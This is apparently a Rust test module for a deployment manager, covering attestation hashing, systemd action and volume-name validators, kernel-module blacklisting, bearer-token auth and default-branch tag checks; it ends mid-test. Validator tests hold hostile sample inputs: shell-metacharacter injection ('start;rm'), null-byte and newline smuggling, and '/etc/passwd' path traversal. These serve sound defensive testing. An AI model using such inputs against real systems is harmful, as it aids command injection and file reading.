    #[test]
    fn started_action_carries_image_for_attestation() {
        let a = DeploymentAction {
            timestamp: "2026-01-01T00:00:00+00:00".into(),
            action: "compose_manager_started".into(),
            container: Some("compose-manager".into()),
            image: Some("nearaidev/compose-manager@sha256:abc".into()),
            ..Default::default()
        };
        let json = canonicalize_actions(&[a.clone()]);
        assert!(
            json.contains("\"image\":\"nearaidev/compose-manager@sha256:abc\""),
            "image must be serialized for attestation; got: {json}"
        );
        let back: Vec<DeploymentAction> = serde_json::from_str(&json).unwrap();
        assert_eq!(back[0].image.as_deref(), Some("nearaidev/compose-manager@sha256:abc"));

        let none = DeploymentAction { action: "compose_up".into(), ..Default::default() };
        assert!(
            !canonicalize_actions(&[none]).contains("image"),
            "image must be omitted when None"
        );
    }

    #[test]
    fn canonicalize_alphabetical_key_order() {
        let a = DeploymentAction {
            timestamp: "2026-01-01T00:00:00+00:00".into(),
            action: "compose_up".into(),
            tag: Some("v1".into()),
            ..Default::default()
        };
        let json = canonicalize_actions(&[a]);
        assert_eq!(
            json,
            r#"[{"action":"compose_up","tag":"v1","timestamp":"2026-01-01T00:00:00+00:00"}]"#
        );
    }

    #[test]
    fn canonicalize_hash_reproducible_in_python() {
        let actions = vec![DeploymentAction {
            timestamp: "2026-01-01T00:00:00+00:00".into(),
            action: "compose_up".into(),
            tag: Some("v1".into()),
            ..Default::default()
        }];
        let canonical = canonicalize_actions(&actions);
        let hash = hex::encode(sha2::Sha256::digest(canonical.as_bytes()));
        // Python: hashlib.sha256(json.dumps([{"action":"compose_up","tag":"v1","timestamp":"2026-01-01T00:00:00+00:00"}], sort_keys=True, separators=(",",":"), ensure_ascii=False).encode()).hexdigest()
        assert_eq!(
            hash,
            "381eb48dc299dafbbcd49c1a009998240f641865f35e435d2f07385c6e6b2a23"
        );
    }

    #[test]
    fn canonicalize_non_ascii_matches_python() {
        // serde_json emits raw UTF-8 for non-ASCII; Python must use
        // ensure_ascii=False to match.
        let actions = vec![DeploymentAction {
            timestamp: "2026-01-01T00:00:00+00:00".into(),
            action: "compose_up".into(),
            tag: Some("café".into()),
            ..Default::default()
        }];
        let canonical = canonicalize_actions(&actions);
        let hash = hex::encode(sha2::Sha256::digest(canonical.as_bytes()));
        // Python: hashlib.sha256(json.dumps([{"action":"compose_up","tag":"café","timestamp":"2026-01-01T00:00:00+00:00"}], sort_keys=True, separators=(",",":"), ensure_ascii=False).encode()).hexdigest()
        assert_eq!(
            hash,
            "1025bd6b9239039058d7fec821e96c83ef1db9331a5b04ec9db8767b3180722a"
        );
    }

    #[test]
    fn load_actions_returns_empty_for_missing_file() {
        let dir = std::env::temp_dir().join("cm-test-nonexistent-xyzzy-12345");
        // Directory doesn't exist — should get NotFound, return empty vec
        let loaded = load_actions_from_disk(&dir);
        assert!(loaded.is_empty());
    }

    #[tokio::test]
    async fn load_actions_returns_empty_for_corrupt_file() {
        let dir = temp_work_dir();
        tokio::fs::write(actions_file(&dir), b"not valid json").await.unwrap();
        let loaded = load_actions_from_disk(&dir);
        assert!(loaded.is_empty());
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[tokio::test]
    async fn persist_is_atomic_tmp_rename() {
        let dir = temp_work_dir();
        persist_actions_to_disk(&dir, &[]).await.unwrap();
        // tmp file must not be left behind after a successful write
        assert!(!dir.join("actions.json.tmp").exists());
        assert!(actions_file(&dir).exists());
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn dstack_action_allowlist_accepts_known_actions() {
        for action in DSTACK_AGENT_ACTIONS {
            assert!(is_valid_dstack_action(action), "expected '{}' valid", action);
        }
    }

    #[test]
    fn dstack_action_allowlist_rejects_unknown_actions() {
        for bad in [
            "",
            "reload",
            "enable",
            "disable",
            "kill",
            "Start",        // case sensitive
            "RESTART",      // case sensitive
            "start ",       // trailing whitespace
            " start",       // leading whitespace
            "start;rm",     // shell metachar attempt
            "start\nstop",  // newline
            "start\0",      // null byte
            "../etc/passwd",
        ] {
            assert!(
                !is_valid_dstack_action(bad),
                "expected '{}' rejected",
                bad.escape_debug()
            );
        }
    }

    #[test]
    fn dstack_unit_is_dstack_guest_agent() {
        // Guard against accidental retargeting. If you legitimately need to
        // change this constant, update this test and audit every call site.
        assert_eq!(DSTACK_AGENT_UNIT, "dstack-guest-agent.service");
    }

    #[test]
    fn systemctl_combined_handles_empty_stderr() {
        let o = SystemctlOutput {
            stdout: "active (running)".into(),
            stderr: String::new(),
            exit_code: Some(0),
            success: true,
        };
        assert_eq!(o.combined(), "active (running)");
    }

    #[test]
    fn systemctl_combined_handles_empty_stdout() {
        let o = SystemctlOutput {
            stdout: String::new(),
            stderr: "Unit not found".into(),
            exit_code: Some(4),
            success: false,
        };
        assert_eq!(o.combined(), "Unit not found");
    }

    #[test]
    fn systemctl_combined_concatenates_both_streams() {
        let o = SystemctlOutput {
            stdout: "out".into(),
            stderr: "err".into(),
            exit_code: Some(1),
            success: false,
        };
        assert_eq!(o.combined(), "out\nerr");
    }

    #[test]
    fn systemctl_combined_handles_both_empty() {
        let o = SystemctlOutput {
            stdout: String::new(),
            stderr: String::new(),
            exit_code: Some(0),
            success: true,
        };
        assert_eq!(o.combined(), "");
    }

    #[test]
    fn algif_blacklist_script_writes_to_run_modprobe_d() {
        // /etc is dm-verity readonly inside dstack-OS CVMs — the script MUST
        // target /run/modprobe.d, which is on tmpfs and writable.
        assert!(
            ALGIF_BLACKLIST_SCRIPT.contains("/run/modprobe.d/disable-algif-aead.conf"),
            "blacklist script must write to /run/modprobe.d"
        );
        assert!(
            !ALGIF_BLACKLIST_SCRIPT.contains("/etc/modprobe.d/"),
            "blacklist script must not target /etc/modprobe.d (rootfs is dm-verity readonly)"
        );
    }

    #[test]
    fn algif_blacklist_script_installs_rule_per_module() {
        // kmod install-rules key on the resolved module name, not on
        // transitive deps — verified live on gpu03 that a rule on the
        // `algif` parent alone does NOT block child loads. We need one
        // explicit `install <name> /bin/true` line for every module we
        // want to block from (auto)loading.
        for m in &["algif_aead", "algif_hash", "algif_skcipher", "algif_rng", "algif"] {
            let rule = format!("install {} /bin/true", m);
            assert!(
                ALGIF_BLACKLIST_SCRIPT.contains(&rule),
                "blacklist script missing install-rule: {}",
                rule
            );
        }
    }

    #[test]
    fn algif_blacklist_script_unloads_running_modules() {
        // If the module was loaded before mitigation, we must explicitly
        // remove it — the modprobe.d install rule only blocks future loads.
        // We also unload sibling algif_* (hash, skcipher, rng) since the
        // parent install-rule blocks new loads but doesn't touch resident
        // siblings.
        for m in &["algif_aead", "algif_hash", "algif_skcipher", "algif_rng", "algif"] {
            assert!(
                ALGIF_BLACKLIST_SCRIPT.contains(m),
                "blacklist script must reference module {}",
                m
            );
        }
        assert!(ALGIF_BLACKLIST_SCRIPT.contains("modprobe -r"));
    }

    #[test]
    fn algif_blacklist_script_fails_fast_on_write_errors() {
        // Regression guard: an earlier draft used `&&`-then-`;` chaining which
        // meant a printf failure (i.e. blacklist file never written) was
        // masked by a trailing `true`, so the script lied about success.
        // `set -e` makes the write half fail loud while still letting
        // `modprobe -r || true` ignore not-loaded modules.
        assert!(
            ALGIF_BLACKLIST_SCRIPT.contains("set -e"),
            "blacklist script must use `set -e` so write failures aren't masked"
        );
    }

    #[test]
    fn algif_blacklist_script_verifies_unload() {
        // The script must fail (exit non-zero) if any algif* module remains
        // loaded after the unload loop — otherwise the caller has no signal
        // that mitigation actually took effect.
        assert!(
            ALGIF_BLACKLIST_SCRIPT.contains("lsmod"),
            "blacklist script must verify with lsmod"
        );
        assert!(
            ALGIF_BLACKLIST_SCRIPT.contains("exit 1"),
            "blacklist script must exit 1 on residual modules"
        );
    }

    #[test]
    fn algif_blacklist_output_combined_handles_all_cases() {
        let empty = AlgifBlacklistOutput {
            stdout: String::new(),
            stderr: String::new(),
            success: true,
        };
        assert_eq!(empty.combined(), "");

        let out_only = AlgifBlacklistOutput {
            stdout: "ok".into(),
            stderr: String::new(),
            success: true,
        };
        assert_eq!(out_only.combined(), "ok");

        let err_only = AlgifBlacklistOutput {
            stdout: String::new(),
            stderr: "bad".into(),
            success: false,
        };
        assert_eq!(err_only.combined(), "bad");

        let both = AlgifBlacklistOutput {
            stdout: "ok".into(),
            stderr: "warn".into(),
            success: true,
        };
        assert_eq!(both.combined(), "ok\nwarn");
    }

    // --- Bearer token auth tests ---

    #[test]
    fn parse_bearer_tokens_single_token() {
        let tokens = parse_bearer_tokens("secret").unwrap();
        assert_eq!(tokens, vec!["secret"]);
    }

    #[test]
    fn parse_bearer_tokens_multiple_tokens() {
        let tokens = parse_bearer_tokens("old-secret,new-secret").unwrap();
        assert_eq!(tokens, vec!["old-secret", "new-secret"]);
    }

    #[test]
    fn parse_bearer_tokens_ignores_whitespace_and_empty_entries() {
        let tokens = parse_bearer_tokens(" old-secret , , new-secret ,,").unwrap();
        assert_eq!(tokens, vec!["old-secret", "new-secret"]);
    }

    #[test]
    fn parse_bearer_tokens_rejects_missing_or_empty() {
        assert!(parse_bearer_tokens("").is_err());
        assert!(parse_bearer_tokens("   ").is_err());
        assert!(parse_bearer_tokens(" , , ").is_err());
    }

    fn auth_header(token: &str) -> HeaderMap {
        let mut headers = HeaderMap::new();
        headers.insert("authorization", format!("Bearer {token}").parse().unwrap());
        headers
    }

    #[test]
    fn verify_bearer_token_accepts_single_configured_token() {
        let expected = vec!["secret".to_string()];
        assert!(verify_bearer_token(&auth_header("secret"), &expected).is_ok());
    }

    #[test]
    fn verify_bearer_token_accepts_either_of_two_configured_tokens() {
        let expected = vec!["old-secret".to_string(), "new-secret".to_string()];
        assert!(verify_bearer_token(&auth_header("old-secret"), &expected).is_ok());
        assert!(verify_bearer_token(&auth_header("new-secret"), &expected).is_ok());
    }

    #[test]
    fn verify_bearer_token_rejects_unknown_token() {
        let expected = vec!["old-secret".to_string(), "new-secret".to_string()];
        let result = verify_bearer_token(&auth_header("someone-elses-secret"), &expected);
        assert!(result.is_err());
        assert_eq!(result.unwrap_err().0, StatusCode::UNAUTHORIZED);
    }

    #[test]
    fn verify_bearer_token_rejects_header_without_bearer_prefix() {
        let expected = vec!["secret".to_string()];
        let mut headers = HeaderMap::new();
        headers.insert("authorization", "secret".parse().unwrap());
        let result = verify_bearer_token(&headers, &expected);
        assert!(result.is_err());
        assert_eq!(result.unwrap_err().0, StatusCode::UNAUTHORIZED);
    }

    #[test]
    fn verify_bearer_token_rejects_missing_header() {
        let expected = vec!["secret".to_string()];
        let result = verify_bearer_token(&HeaderMap::new(), &expected);
        assert!(result.is_err());
    }

    #[test]
    fn verify_bearer_token_raw_accepts_any_configured_token() {
        let expected = vec!["old-secret".to_string(), "new-secret".to_string()];
        assert!(verify_bearer_token_raw(&auth_header("old-secret"), &expected).is_ok());
        assert!(verify_bearer_token_raw(&auth_header("new-secret"), &expected).is_ok());
        assert!(verify_bearer_token_raw(&auth_header("unknown"), &expected).is_err());
    }

    // --- Compose lock tests ---

    fn make_test_state() -> Arc<AppState> {
        Arc::new(AppState {
            bearer_tokens: vec!["test-token".into()],
            github_owner: "test".into(),
            github_repo_name: "test".into(),
            github_api_base: url::Url::parse(GITHUB_API_BASE).unwrap(),
            github_raw_base: url::Url::parse(GITHUB_RAW_BASE).unwrap(),
            default_branch: OnceCell::new(),
            min_tag_age_hours: 0,
            work_dir: PathBuf::from("/tmp/compose-manager-test"),
            env_files: vec![],
            slack_webhook_url: None,
            instance_label: "test-host".into(),
            deployed_projects: StdRwLock::new(Default::default()),
            deployed_tag: StdRwLock::new(None),
            deployed_commit: StdRwLock::new(None),
            deployed_file: StdRwLock::new(None),
            deployed_file_sha256: StdRwLock::new(None),
            actions: RwLock::new(vec![]),
            http: reqwest::Client::new(),
            compose_lock: Arc::new(Mutex::new(())),
            in_flight: Arc::new(StdMutex::new(None)),
            running_image: None,
        })
    }

    #[tokio::test]
    async fn compose_lock_acquire_succeeds_when_free() {
        let state = make_test_state();
        let result = state.try_acquire_compose_lock(
            "compose_up",
            Some("v1".into()),
            Some("docker-compose.yml".into()),
            vec![],
            None,
        ).await;
        assert!(result.is_ok(), "lock should be acquirable when no one holds it");
    }

    #[tokio::test]
    async fn compose_lock_rejects_concurrent_request() {
        let state = make_test_state();
        let _guard = state.try_acquire_compose_lock(
            "compose_up",
            Some("v1".into()),
            Some("a.yaml".into()),
            vec![],
            None,
        ).await.unwrap();
        // While the first guard is held, a second acquire must fail.
        let result = state.try_acquire_compose_lock(
            "compose_down",
            Some("v2".into()),
            Some("b.yaml".into()),
            vec![],
            None,
        ).await;
        assert!(result.is_err(), "lock should reject when already held");
    }

    #[tokio::test]
    async fn compose_lock_releases_on_drop() {
        let state = make_test_state();
        {
            let _guard = state.try_acquire_compose_lock(
                "compose_up",
                Some("v1".into()),
                Some("a.yaml".into()),
                vec![],
                None,
            ).await.unwrap();
        } // guard dropped here
        // After dropping, the lock should be available again.
        let result = state.try_acquire_compose_lock(
            "compose_down",
            Some("v2".into()),
            Some("b.yaml".into()),
            vec![],
            None,
        ).await;
        assert!(result.is_ok(), "lock should be available after guard is dropped");
    }

    #[tokio::test]
    async fn in_flight_cleared_on_drop() {
        let state = make_test_state();
        {
            let _guard = state.try_acquire_compose_lock(
                "compose_up",
                Some("v1".into()),
                Some("a.yaml".into()),
                vec!["svc".into()],
                None,
            ).await.unwrap();
            let in_flight = state.in_flight.lock().unwrap().clone();
            assert!(in_flight.is_some(), "in_flight should be set while lock is held");
            assert_eq!(in_flight.unwrap().action, "compose_up");
        }
        // After dropping the ComposeGuard, in_flight must be cleared
        // (ComposeGuard::Drop clears it).
        let in_flight = state.in_flight.lock().unwrap().clone();
        assert!(in_flight.is_none(), "in_flight should be cleared after ComposeGuard drops");
    }

    #[tokio::test]
    async fn in_flight_reflects_current_action() {
        let state = make_test_state();
        let _guard = state.try_acquire_compose_lock("docker_clean", None, None, vec![], None).await.unwrap();
        let in_flight = state.in_flight.lock().unwrap().clone().unwrap();
        assert_eq!(in_flight.action, "docker_clean");
        assert_eq!(in_flight.tag, None);
    }

    #[tokio::test]
    async fn in_flight_carries_operation_metadata() {
        let state = make_test_state();
        let _guard = state.try_acquire_compose_lock(
            "docker_restart",
            None,
            None,
            vec![],
            Some("vllm-test".into()),
        ).await.unwrap();
        let in_flight = state.in_flight.lock().unwrap().clone().unwrap();
        assert_eq!(in_flight.action, "docker_restart");
        assert_eq!(in_flight.container.as_deref(), Some("vllm-test"));
    }

    #[test]
    fn operation_status_response_includes_null_when_idle() {
        let response = OperationStatusResponse {
            status: "ok".into(),
            in_flight: None,
        };
        let json = serde_json::to_string(&response).unwrap();
        assert_eq!(json, r#"{"status":"ok","in_flight":null}"#);
    }

    // --- Slack notification tests ---

    fn sample_action(action: &str) -> DeploymentAction {
        DeploymentAction {
            timestamp: "2026-01-01T00:00:00+00:00".into(),
            action: action.into(),
            image: None,
            tag: None,
            commit: None,
            file: None,
            file_sha256: None,
            services: vec![],
            container: None,
        }
    }

    #[test]
    fn format_deploy_success_includes_host_tag_file_services_actor() {
        let a = DeploymentAction {
            file: Some("glm.yaml".into()),
            tag: Some("v0.0.165".into()),
            services: vec!["nginx".into(), "proxy".into()],
            ..sample_action("compose_up")
        };
        let msg = notify::format_message(&a, "gpu23", "ansible", Some(true));
        assert!(msg.starts_with(":rocket:"), "got: {msg}");
        assert!(msg.contains("Deployed"), "got: {msg}");
        assert!(msg.contains("gpu23"));
        assert!(msg.contains("glm.yaml"));
        assert!(msg.contains("v0.0.165"));
        assert!(msg.contains("nginx, proxy"));
        assert!(msg.contains("by ansible"));
    }

    #[test]
    fn format_deploy_failure_uses_x_and_failed_wording() {
        let a = sample_action("compose_up");
        let msg = notify::format_message(&a, "gpu23", "ci", Some(false));
        assert!(msg.starts_with(":x:"), "got: {msg}");
        assert!(msg.contains("Deploy failed"), "got: {msg}");
        // No grammatically-broken "Deploy failed succeeded" etc.
        assert!(!msg.contains("succeeded"));
    }

    #[test]
    fn format_compose_down_reads_naturally() {
        let a = DeploymentAction {
            tag: Some("v1".into()),
            file: Some("small-models.yaml".into()),
            ..sample_action("compose_down")
        };
        let msg = notify::format_message(&a, "gpu02", "dashboard", Some(true));
        assert!(msg.contains("Stopped"), "got: {msg}");
        assert!(!msg.contains("Stopped succeeded"), "got: {msg}");
        assert!(msg.contains("gpu02"));
        assert!(msg.contains("small-models.yaml"));
        assert!(msg.contains("by dashboard"));
    }

    #[test]
    fn format_docker_restart_names_container() {
        let a = DeploymentAction {
            container: Some("vllm".into()),
            ..sample_action("docker_restart")
        };
        let msg = notify::format_message(&a, "gpu11", "dashboard", Some(true));
        assert!(msg.contains("Restarted container"), "got: {msg}");
        assert!(msg.contains("vllm"));
        assert!(msg.contains("gpu11"));
    }

    #[test]
    fn format_dstack_agent_uses_past_tense_on_success() {
        let a = sample_action("dstack_agent_stop");
        let msg = notify::format_message(&a, "agent2", "dashboard", Some(true));
        assert!(msg.contains("dstack-agent stopped"), "got: {msg}");
        let a2 = sample_action("dstack_agent_restart");
        let msg2 = notify::format_message(&a2, "agent2", "ci", Some(false));
        assert!(msg2.starts_with(":x:"), "got: {msg2}");
        assert!(msg2.contains("dstack-agent restart failed"), "got: {msg2}");
    }

    #[test]
    fn format_falls_back_to_unknown_host_when_label_empty() {
        let a = sample_action("compose_up");
        let msg = notify::format_message(&a, "", "automation", Some(true));
        assert!(msg.contains("unknown-host"), "got: {msg}");
    }

    #[test]
    fn extract_actor_defaults_to_automation_when_absent() {
        let headers = HeaderMap::new();
        assert_eq!(extract_actor(&headers), "automation");
    }

    #[test]
    fn extract_actor_reads_and_sanitizes_header() {
        let mut headers = HeaderMap::new();
        headers.insert("x-triggered-by", "ansible@gpu23".parse().unwrap());
        assert_eq!(extract_actor(&headers), "ansible@gpu23");

        // Header lookup is case-insensitive and an empty value falls back.
        let mut h2 = HeaderMap::new();
        h2.insert("X-Triggered-By", "   ".parse().unwrap());
        assert_eq!(extract_actor(&h2), "automation");
    }

    #[test]
    fn gpu_indices_from_device_requests_and_env() {
        // DeviceRequests numeric IDs + NVIDIA_VISIBLE_DEVICES env, deduped.
        let v = serde_json::json!([{
            "HostConfig": { "DeviceRequests": [{ "DeviceIDs": ["0", "1"] }] },
            "Config": { "Env": ["FOO=bar", "NVIDIA_VISIBLE_DEVICES=1,2"] }
        }]);
        let mut idx = gpu_indices_from_inspect(&v);
        idx.sort_unstable();
        assert_eq!(idx, vec![0, 1, 2]);
    }

    #[test]
    fn gpu_indices_ignores_non_numeric_and_all() {
        // "all" / UUID device IDs aren't mappable to nvidia-smi indices.
        let v = serde_json::json!([{
            "HostConfig": { "DeviceRequests": [{ "DeviceIDs": ["GPU-abc"] }] },
            "Config": { "Env": ["NVIDIA_VISIBLE_DEVICES=all"] }
        }]);
        assert!(gpu_indices_from_inspect(&v).is_empty());
    }

    #[test]
    fn parse_nvidia_smi_rows() {
        let out = "0, 81920, 1024, 33\n1, 81920, 40000, 95\nbad line\n";
        let m = parse_nvidia_smi(out);
        assert_eq!(m.get(&0), Some(&(81920u64, 1024u64, 33u32)));
        assert_eq!(m.get(&1), Some(&(81920u64, 40000u64, 95u32)));
        assert_eq!(m.len(), 2);
    }

    #[test]
    fn parse_human_size_decimal_units() {
        assert_eq!(parse_human_size("0B"), Some(0));
        assert_eq!(parse_human_size("512MB"), Some(512_000_000));
        assert_eq!(parse_human_size("1.5GB"), Some(1_500_000_000));
        assert_eq!(parse_human_size("12.3kB"), Some(12_300));
        assert_eq!(parse_human_size("garbage"), None);
    }

    #[test]
    fn docker_volume_name_grammar() {
        assert!(is_valid_docker_volume_name("huggingface_cache"));
        assert!(is_valid_docker_volume_name("vllm-cache.1"));
        assert!(is_valid_docker_volume_name("a"));
        // Must start alphanumeric; no path/spaces/colons.
        assert!(!is_valid_docker_volume_name("_leading"));
        assert!(!is_valid_docker_volume_name("/etc/passwd"));
        assert!(!is_valid_docker_volume_name("has space"));
        assert!(!is_valid_docker_volume_name("name:with:colon"));
        assert!(!is_valid_docker_volume_name(""));
    }

    #[test]
    fn parse_volume_sizes_reads_local_volumes_table() {
        let df = "\
Images space usage:
REPOSITORY  TAG  SIZE
foo         a    100MB

Local Volumes space usage:
VOLUME NAME            LINKS     SIZE
huggingface_cache      2         120GB
vllm_cache             1         3.5GB

Build cache usage: 0B
";
        let sizes = parse_volume_sizes(df);
        assert_eq!(sizes.get("huggingface_cache"), Some(&120_000_000_000));
        assert_eq!(sizes.get("vllm_cache"), Some(&3_500_000_000));
        // The images-section row must not leak into volume sizes.
        assert!(!sizes.contains_key("foo"));
    }

    // --- deploy tags must be on the default branch ---

    const MAIN_HEAD: &str = "1111111111111111111111111111111111111111";
    /// An older commit on the default branch; the tag `v1.2.3` points at it.
    const MAIN_OLD: &str = "2222222222222222222222222222222222222222";
    /// Head of the branch `feature`, which forked from `MAIN_OLD`.
    const SIDE_BRANCH: &str = "3333333333333333333333333333333333333333";
    /// A commit ahead of the default branch.
    const AHEAD_OF_MAIN: &str = "4444444444444444444444444444444444444444";
    /// A commit the comparison endpoint does not know.
    const NOT_COMPARABLE: &str = "5555555555555555555555555555555555555555";
    /// A commit for which the comparison endpoint fails.
    const COMPARE_FAILS: &str = "6666666666666666666666666666666666666666";
    /// A new commit on the default branch; the tag `v2.0.0` points at it.
    const MAIN_NEW: &str = "7777777777777777777777777777777777777777";
    /// A commit on the default branch whose SHA contains letters.
    const MAIN_HEX: &str = "abcdef0123456789abcdef0123456789abcdef01";
    /// Commits for which the comparison names another base commit, none, or
    /// one without a date.
    const OTHER_BASE: &str = "8888888888888888888888888888888888888888";
    const NO_BASE: &str = "9999999999999999999999999999999999999999";
    const NO_BASE_DATE: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    /// Default branch names for which the fake ref lookup answers oddly.
    const MISSING_BRANCH: &str = "missing";
    const OTHER_REF: &str = "other-ref";
    const SHORT_SHA: &str = "short-sha";

    /// A commit as GitHub describes it. Every commit is from 2020 except
    /// `MAIN_NEW`, which was just made.
    fn fake_commit(sha: &str) -> serde_json::Value {
        let date = if sha == MAIN_NEW { Timestamp::now().to_string() } else { "2020-01-01T00:00:00Z".into() };
        serde_json::json!({"sha": sha, "commit": {"committer": {"date": date}}})
    }

    /// Answers the four GitHub REST calls made for repository `o/r`. A ref that
    /// does not exist is 422 for a commit lookup and 404 for the other calls.
    /// A commit is only looked up by one path segment, as more segments can
    /// name something else, such as the commit's status. The comparison is only
    /// known between two commits, never by branch name.
    fn fake_github_response(path: &str, default_branch: &str) -> Response {
        let ok = |v: serde_json::Value| Json(v).into_response();
        let Some(rest) = path.strip_prefix("/repos/o/r") else {
            return StatusCode::NOT_FOUND.into_response();
        };
        if rest.is_empty() {
            return ok(serde_json::json!({"default_branch": default_branch}));
        }
        if let Some(segment) = rest.strip_prefix("/commits/") {
            if segment.contains('/') {
                return StatusCode::NOT_FOUND.into_response();
            }
            let reference = segment.replace("%2F", "/");
            let sha = match reference.as_str() {
                "v1.2.3" | "release/v1" => MAIN_OLD,
                "v2.0.0" => MAIN_NEW,
                "main" => MAIN_HEAD,
                "feature" => SIDE_BRANCH,
                "other-base" => OTHER_BASE,
                "short-id" => &MAIN_HEX[..7],
                "empty-id" => "",
                MAIN_HEAD | MAIN_OLD | MAIN_NEW | SIDE_BRANCH | AHEAD_OF_MAIN | NOT_COMPARABLE | COMPARE_FAILS => &reference,
                _ if reference == MAIN_HEX.to_uppercase() || reference == MAIN_HEX[..7] => MAIN_HEX,
                _ => return StatusCode::UNPROCESSABLE_ENTITY.into_response(),
            };
            return ok(fake_commit(sha));
        }
        if let Some(branch) = rest.strip_prefix("/git/ref/heads/") {
            if branch != default_branch || branch == MISSING_BRANCH {
                return StatusCode::NOT_FOUND.into_response();
            }
            let name = if branch == OTHER_REF { "refs/heads/other-ref-2".into() } else { format!("refs/heads/{}", branch) };
            let sha = if branch == SHORT_SHA { &MAIN_HEAD[..7] } else { MAIN_HEAD };
            return ok(serde_json::json!({"ref": name, "object": {"type": "commit", "sha": sha}}));
        }
        if let Some(basehead) = rest.strip_prefix("/compare/") {
            let Some(sha) = basehead.strip_suffix(&format!("...{}", MAIN_HEAD)) else {
                return StatusCode::NOT_FOUND.into_response();
            };
            let (status, behind_by, merge_base) = match sha {
                MAIN_HEAD => ("identical", 0, MAIN_HEAD),
                MAIN_OLD | MAIN_NEW | MAIN_HEX | OTHER_BASE | NO_BASE | NO_BASE_DATE => ("ahead", 0, sha),
                SIDE_BRANCH => ("diverged", 2, MAIN_OLD),
                AHEAD_OF_MAIN => ("behind", 1, MAIN_HEAD),
                COMPARE_FAILS => return StatusCode::INTERNAL_SERVER_ERROR.into_response(),
                _ => return StatusCode::NOT_FOUND.into_response(),
            };
            let mut comparison = serde_json::json!({
                "status": status,
                "ahead_by": 7,
                "behind_by": behind_by,
                "base_commit": fake_commit(if sha == OTHER_BASE { MAIN_OLD } else { sha }),
                "merge_base_commit": {"sha": merge_base},
            });
            match sha {
                NO_BASE => drop(comparison.as_object_mut().unwrap().remove("base_commit")),
                NO_BASE_DATE => comparison["base_commit"]["commit"]["committer"] = serde_json::Value::Null,
                _ => {}
            }
            return ok(comparison);
        }
        StatusCode::NOT_FOUND.into_response()
    }

    /// A test state whose GitHub API and compose file downloads go to a local
    /// server for repository `o/r`, plus the path and query of every request
    /// that server received. It has no files to download. The first
    /// `failing_repo_lookups` default-branch lookups answer 503.
    async fn fake_github(
        default_branch: &'static str,
        failing_repo_lookups: usize,
    ) -> (Arc<AppState>, Arc<StdMutex<Vec<String>>>) {
        fake_github_failing(default_branch, move |earlier, path| {
            let lookups = earlier.iter().filter(|r| r.as_str() == "/repos/o/r").count();
            (path == "/repos/o/r" && lookups < failing_repo_lookups).then_some(StatusCode::SERVICE_UNAVAILABLE)
        })
        .await
    }

    /// Like `fake_github`, but `fail` sees the earlier requests and the path of
    /// this one, and may answer with a status instead.
    async fn fake_github_failing(
        default_branch: &'static str,
        fail: impl Fn(&[String], &str) -> Option<StatusCode> + Clone + Send + Sync + 'static,
    ) -> (Arc<AppState>, Arc<StdMutex<Vec<String>>>) {
        let requests = Arc::new(StdMutex::new(Vec::<String>::new()));
        let seen = requests.clone();
        let app = Router::new().fallback(move |uri: axum::http::Uri| {
            let (seen, fail) = (seen.clone(), fail.clone());
            async move {
                let failure = {
                    let mut seen = seen.lock().unwrap();
                    let failure = fail(&seen, uri.path());
                    seen.push(uri.path_and_query().map(|p| p.to_string()).unwrap_or_default());
                    failure
                };
                match failure {
                    Some(status) => status.into_response(),
                    None => fake_github_response(uri.path(), default_branch),
                }
            }
        });
        let listener = tokio::net::TcpListener::bind((std::net::Ipv4Addr::LOCALHOST, 0))
            .await
            .unwrap();
        let base = format!("http://{}/", listener.local_addr().unwrap());
        tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });

        let mut state = make_test_state();
        let config = Arc::get_mut(&mut state).unwrap();
        config.github_owner = "o".into();
        config.github_repo_name = "r".into();
        config.github_api_base = url::Url::parse(&base).unwrap();
        config.github_raw_base = config.github_api_base.clone();
        config.http = reqwest::Client::builder().no_proxy().build().unwrap();
        (state, requests)
    }

    fn head_request(branch: &str) -> String {
        format!("/repos/o/r/git/ref/heads/{}", branch)
    }

    fn compare_request(sha: &str) -> String {
        format!("/repos/o/r/compare/{}...{}?per_page=1&page=2", sha, MAIN_HEAD)
    }

    #[tokio::test]
    async fn deploy_tag_accepts_a_release_tag_and_default_branch_commits() {
        let (state, requests) = fake_github("main", 0).await;
        // a release tag, the commit it points at, the branch head, the branch name
        for (tag, sha) in [("v1.2.3", MAIN_OLD), (MAIN_OLD, MAIN_OLD), (MAIN_HEAD, MAIN_HEAD), ("main", MAIN_HEAD)] {
            let info = validate_deploy_tag(&state, tag).await.unwrap_or_else(|(code, msg)| panic!("{}: {} {}", tag, code, msg));
            assert_eq!(info.commit_sha, sha, "{}", tag);
        }
        let requests = requests.lock().unwrap();
        // The resolved commit is compared with the head of the default branch,
        // both as commit SHAs.
        assert_eq!(requests.iter().filter(|r| **r == compare_request(MAIN_OLD)).count(), 2);
        assert_eq!(requests.iter().filter(|r| **r == compare_request(MAIN_HEAD)).count(), 2);
        assert_eq!(requests.iter().filter(|r| r.starts_with("/repos/o/r/compare/")).count(), 4);
        // Only the tag and the branch name need a commit lookup.
        let lookups: Vec<_> = requests.iter().filter(|r| r.starts_with("/repos/o/r/commits/")).collect();
        assert_eq!(lookups, ["/repos/o/r/commits/v1.2.3", "/repos/o/r/commits/main"]);
        // The default branch name is looked up once, its head for every request.
        assert_eq!(requests.iter().filter(|r| r.as_str() == "/repos/o/r").count(), 1);
        assert_eq!(requests.iter().filter(|r| **r == head_request("main")).count(), 4);
    }

    #[tokio::test]
    async fn deploy_tag_refuses_a_commit_that_is_not_on_the_default_branch() {
        let (state, requests) = fake_github("main", 0).await;
        // a branch name, its head commit, a commit ahead of the default branch,
        // a commit GitHub cannot compare with it
        for tag in ["feature", SIDE_BRANCH, AHEAD_OF_MAIN, NOT_COMPARABLE] {
            let (code, msg) = validate_deploy_tag(&state, tag).await.err().expect(tag);
            assert_eq!(code, StatusCode::BAD_REQUEST, "{}: {}", tag, msg);
            assert!(msg.contains("is not on the default branch") && msg.contains("'main'"), "{}", msg);
        }
        assert!(requests.lock().unwrap().contains(&compare_request(SIDE_BRANCH)));
        // compose_down only records its tag, so it keeps the previous rule.
        assert_eq!(validate_tag(&state, "feature").await.ok().map(|i| i.commit_sha).as_deref(), Some(SIDE_BRANCH));
    }

    #[tokio::test]
    async fn deploy_tag_is_refused_when_github_cannot_confirm_it() {
        let (state, _) = fake_github("main", 1).await;
        // The first default-branch lookup fails; nothing is remembered.
        let (code, msg) = validate_deploy_tag(&state, MAIN_OLD).await.err().unwrap();
